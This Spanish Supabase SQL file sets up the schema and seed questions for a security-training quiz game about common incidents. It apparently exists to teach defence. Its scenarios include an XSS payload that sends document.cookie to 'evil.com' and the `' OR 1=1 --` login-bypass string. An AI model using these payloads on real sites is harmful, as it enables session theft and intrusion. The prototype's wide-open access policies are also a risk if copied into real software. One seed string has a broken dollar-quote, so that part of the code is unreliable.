-- Dev Incident Simulator: esquema + datos semilla
-- Pega este archivo completo en Supabase > SQL Editor > Run

create table if not exists public.incidents (
  id text primary key,
  realm text not null default 'aire',     -- reino: aire, tierra, agua, fuego
  title text not null,
  severity text not null default 'SEV-2',
  description text not null,
  options jsonb not null,          -- arreglo de 4 respuestas
  correct int not null,            -- índice (0-3) de la respuesta correcta
  concept text not null,           -- concepto de seguridad real
  explanation text not null,       -- qué pasó
  prevention text not null,        -- cómo prevenirlo
  fun_fact text not null,          -- dato interesante
  created_at timestamptz default now()
);

-- por si ya corriste una versión anterior de este SQL
alter table public.incidents add column if not exists realm text not null default 'aire';

create table if not exists public.games (
  id uuid primary key default gen_random_uuid(),
  room_code text not null,
  host_name text,
  postmortem text,
  created_at timestamptz default now()
);

create table if not exists public.scores (
  id bigint generated always as identity primary key,
  game_id uuid references public.games(id) on delete cascade,
  player_name text not null,
  points int not null default 0,
  resolved int not null default 0,
  failed int not null default 0,
  created_at timestamptz default now()
);

-- Progreso por reinos (mapa de niveles)
create table if not exists public.progress (
  id bigint generated always as identity primary key,
  player_name text not null,
  realm text not null,
  completed_at timestamptz default now(),
  unique (player_name, realm)
);
alter table public.progress enable row level security;
drop policy if exists "leer progreso" on public.progress;
create policy "leer progreso" on public.progress for select using (true);
drop policy if exists "guardar progreso" on public.progress;
create policy "guardar progreso" on public.progress for insert with check (true);

-- Seguridad: RLS activado (¡el mismo concepto que enseña el juego!)
alter table public.incidents enable row level security;
alter table public.games enable row level security;
alter table public.scores enable row level security;

-- Prototipo de hackatón: cualquiera puede leer incidentes y guardar/leer partidas.
-- Para producción: agrega Supabase Auth y limita insert a usuarios autenticados.
drop policy if exists "leer incidentes" on public.incidents;
create policy "leer incidentes" on public.incidents for select using (true);

drop policy if exists "leer partidas" on public.games;
create policy "leer partidas" on public.games for select using (true);
drop policy if exists "crear partidas" on public.games;
create policy "crear partidas" on public.games for insert with check (true);
drop policy if exists "guardar post-mortem" on public.games;
create policy "guardar post-mortem" on public.games for update using (true) with check (true);

drop policy if exists "leer puntajes" on public.scores;
create policy "leer puntajes" on public.scores for select using (true);
drop policy if exists "guardar puntajes" on public.scores;
create policy "guardar puntajes" on public.scores for insert with check (true);

-- Ranking histórico (Hall of Fame / Hall of Shame)
create or replace view public.leaderboard with (security_invoker = true) as
  select player_name, sum(points) as total_points, sum(resolved) as resolved, sum(failed) as failed, count(*) as games
  from public.scores group by player_name order by total_points desc limit 20;

-- Datos semilla
insert into public.incidents (id, realm, title, severity, description, options, correct, concept, explanation, prevention, fun_fact) values
  ($t$phishing-ceo$t$, $t$aire$t$, $t$El CEO te pide gift cards urgente$t$, $t$SEV-2$t$, $t$Llega un correo de 'ceo.empresa@gmai1.com': 'Necesito 10 gift cards de $50 YA, estoy en reunión, no me llames 🙏'.$t$, $t$["Comprarlas rápido, es el jefe","Responder el correo pidiendo confirmación","Verificar por otro canal (Slack/teléfono) y reportarlo como phishing","Reenviarlo a todo el equipo para que alguien lo resuelva"]$t$::jsonb, 2, $t$Phishing / Business Email Compromise$t$, $t$Urgencia + autoridad + dominio raro (gmai1 con un '1') = phishing de manual. Responder al mismo correo solo confirma al atacante que tu cuenta está viva.$t$, $t$Verifica siempre por un canal distinto, revisa el dominio real del remitente y reporta al equipo de seguridad.$t$, $t$El fraude BEC le cuesta a las empresas miles de millones de dólares al año según el FBI (IC3): es más rentable que el ransomware.$t$),
  ($t$aws-key-commit$t$, $t$fuego$t$, $t$Tu AWS key está en GitHub (público)$t$, $t$SEV-1$t$, $t$Hiciste 'git add .' con el .env incluido y pusheaste a un repo público. Hace 4 minutos. Ya hay 37 instancias minando cripto en tu cuenta.$t$, $t$["Borrar el archivo en un nuevo commit y listo","Revocar/rotar la clave de inmediato y luego limpiar el historial","Hacer el repo privado y rezar","Cambiarle el nombre al archivo a .env.old"]$t$::jsonb, 1, $t$Secretos en el control de versiones$t$, $t$Un nuevo commit no borra el historial: la clave sigue ahí. Los bots escanean GitHub en segundos buscando credenciales.$t$, $t$Pon .env en .gitignore, usa secret scanning y pre-commit hooks (gitleaks), y ante una fuga: ROTAR primero, limpiar después.$t$, $t$Investigaciones han mostrado que claves filtradas en GitHub pueden ser explotadas en menos de un minuto tras el push.$t$),
  ($t$sql-injection-login$t$, $t$agua$t$, $t$Alguien se llama ' OR 1=1 --$t$, $t$SEV-1$t$, $t$Un usuario entró al panel de admin con el username "' OR 1=1 --". Tu query era: "SELECT * FROM users WHERE name='" + input + "'".$t$, $t$["Bloquear el carácter ' en el frontend","Usar consultas parametrizadas / prepared statements","Pasar el input a mayúsculas","Agregar un captcha"]$t$::jsonb, 1, $t$SQL Injection$t$, $t$Concatenar input del usuario en SQL permite que ese input se convierta en código. La validación en el frontend se salta con un curl.$t$, $t$Consultas parametrizadas, ORM/query builders, mínimo privilegio en la DB y nunca confiar en el cliente.$t$, $t$SQL Injection lleva más de 25 años existiendo y sigue apareciendo en el OWASP Top 10 (dentro de 'Injection').$t$),
  ($t$xss-comments$t$, $t$agua$t$, $t$Los comentarios ahora ejecutan JavaScript$t$, $t$SEV-2$t$, $t$Alguien comentó <script>fetch('evil.com?c='+document.cookie)</script> y tu app lo renderiza con innerHTML. Todos los que leen el post están regalando su sesión.$t$, $t$["Escapar/sanitizar el output y evitar innerHTML con datos de usuarios","Borrar ese comentario y seguir igual","Ocultar los comentarios con CSS","Pedirle amablemente al usuario que no lo haga más"]$t$::jsonb, 0, $t$Cross-Site Scripting (XSS)$t$, $t$Si insertas HTML de usuarios sin escapar, el navegador lo ejecuta como código de tu propia página.$t$, $t$Escapa el output (React lo hace por defecto), evita dangerouslySetInnerHTML, usa DOMPurify, cookies HttpOnly y una Content-Security-Policy.$t$, $t$El gusano 'Samy' (2005) usó XSS en MySpace y sumó más de un millón de amigos en menos de 20 horas.$t$),
  ($t$public-bucket$t$, $t$tierra$t$, $t$El bucket 'backups-prod' es público$t$, $t$SEV-1$t$, $t$Un periodista te escribe: 'Hola, ¿sabían que su bucket con 2 millones de RUTs está abierto? ¿Comentarios?'.$t$, $t$["Responderle al periodista primero","Renombrar el bucket a 'no-mirar'","Cerrar el acceso público, revisar logs de acceso y escalar a seguridad/legal","Borrar el bucket completo sin revisar nada"]$t$::jsonb, 2, $t$Mala configuración de almacenamiento en la nube$t$, $t$Contener primero (cerrar acceso), luego investigar (logs: ¿quién descargó qué?) y notificar según la ley. Borrar todo destruye evidencia.$t$, $t$Bloquear acceso público por defecto, políticas de mínimo privilegio, y en Supabase Storage usar buckets privados + RLS.$t$, $t$La 'security misconfiguration' es una de las causas más comunes de filtraciones masivas en la nube.$t$),
  ($t$rls-off$t$, $t$tierra$t$, $t$Cualquiera puede leer la tabla 'salaries'$t$, $t$SEV-1$t$, $t$Tu app usa la anon key en el frontend (normal) pero la tabla 'salaries' no tiene Row Level Security. Un intern la abrió desde la consola del navegador.$t$, $t$["Esconder la anon key en una variable con otro nombre","Activar RLS y crear políticas que limiten quién lee qué","Ofuscar el JavaScript","Cambiar el nombre de la tabla a 'x_s_9'"]$t$::jsonb, 1, $t$Control de acceso / Row Level Security$t$, $t$La anon key es pública por diseño. Lo que protege tus datos son las políticas RLS en la base de datos, no esconder la clave.$t$, $t$Activa RLS en toda tabla expuesta, escribe políticas explícitas y nunca uses la service_role key en el cliente.$t$, $t$Broken Access Control es el #1 del OWASP Top 10 2021.$t$),
  ($t$password-123$t$, $t$aire$t$, $t$La contraseña del admin es 'admin123'$t$, $t$SEV-2$t$, $t$Un bot probó 'admin/admin123' en tu login a las 3 AM y entró al primer intento. El post-it en el monitor también decía lo mismo.$t$, $t$["Cambiarla a 'admin1234'","Activar MFA, rate limiting y usar contraseñas largas desde un gestor","Esconder la página de login en /admin-secreto","Pedir que cambien la clave cada semana"]$t$::jsonb, 1, $t$Credenciales débiles / fuerza bruta$t$, $t$Los bots prueban listas de contraseñas comunes todo el día. Sin límite de intentos ni MFA, es cuestión de tiempo.$t$, $t$MFA, rate limiting / bloqueo por intentos, gestor de contraseñas y frases largas. Cambiarla seguido sin motivo empeora las contraseñas.$t$, $t123456' aparece año tras año en los rankings de contraseñas más usadas del mundo.$t$),
  ($t$npm-typosquat$t$, $t$fuego$t$, $t$Instalaste 'reactt' (con doble t)$t$, $t$SEV-2$t$, $t$npm install reactt. Funciona igual... pero su postinstall subió tus variables de entorno a un servidor random.$t$, $t$["Desinstalarlo y no decir nada","Quitar el paquete, rotar los secretos expuestos y revisar el lockfile","Seguir usándolo porque funciona","Instalar 'reacttt' para comparar"]$t$::jsonb, 1, $t$Ataques a la cadena de suministro (typosquatting)$t$, $t$Paquetes con nombres casi iguales a los populares pueden ejecutar código al instalarse. Si se ejecutó, asume que tus secretos se filtraron.$t$, $t$Revisa nombres y autores, usa lockfiles, npm audit / herramientas de SCA, y considera --ignore-scripts en CI.$t$, $t$En 2018 el paquete event-stream fue comprometido para robar billeteras de cripto: tenía millones de descargas semanales.$t$),
  ($t$logs-passwords$t$, $t$tierra$t$, $t$Los logs guardan contraseñas en texto plano$t$, $t$SEV-3$t$, $t$Para debuggear pusiste console.log(req.body) en el login. Hace 6 meses. Los logs se comparten con 3 proveedores externos.$t$, $t$["Borrar el console.log, purgar los logs afectados y forzar cambio de contraseñas","Dejarlo, total nadie lee los logs","Encriptar el monitor","Cambiar console.log por console.info"]$t$::jsonb, 0, $t$Exposición de datos sensibles en logs$t$, $t$Los logs se copian, se exportan y los lee mucha gente. Cualquier secreto ahí está, en la práctica, filtrado.$t$, $t$Nunca loguees cuerpos completos de requests, aplica redacción (masking) de campos sensibles y revisa qué sale a terceros.$t$, $t$Varias grandes tecnológicas han tenido que pedir a millones de usuarios cambiar su contraseña por haberlas guardado en logs internos.$t$),
  ($t$cors-star$t$, $t$aire$t$, $t$CORS: Access-Control-Allow-Origin: * con credenciales$t$, $t$SEV-3$t$, $t$Para que 'deje de dar error' configuraste CORS para aceptar cualquier origen y reflejas el Origin con credenciales. Ahora cualquier sitio puede hablar con tu API como el usuario logueado.$t$, $t$["Permitir solo orígenes conocidos (allowlist) y revisar qué endpoints usan cookies","Desactivar CORS en el navegador","Agregar más asteriscos","Mover la API a otro puerto"]$t$::jsonb, 0, $t$Configuración insegura de CORS$t$, $t$CORS es una relajación controlada de la Same-Origin Policy. Abrirla para todos con credenciales permite que sitios maliciosos lean respuestas privadas.$t$, $t$Allowlist de orígenes, no reflejar el Origin a ciegas y usar tokens en headers en vez de cookies cuando se pueda.$t$, $t$CORS no protege tu servidor: protege al usuario en su navegador. Un curl ignora CORS completamente.$t$)
on conflict (id) do update set realm=excluded.realm, title=excluded.title, severity=excluded.severity, description=excluded.description, options=excluded.options, correct=excluded.correct, concept=excluded.concept, explanation=excluded.explanation, prevention=excluded.prevention, fun_fact=excluded.fun_fact;
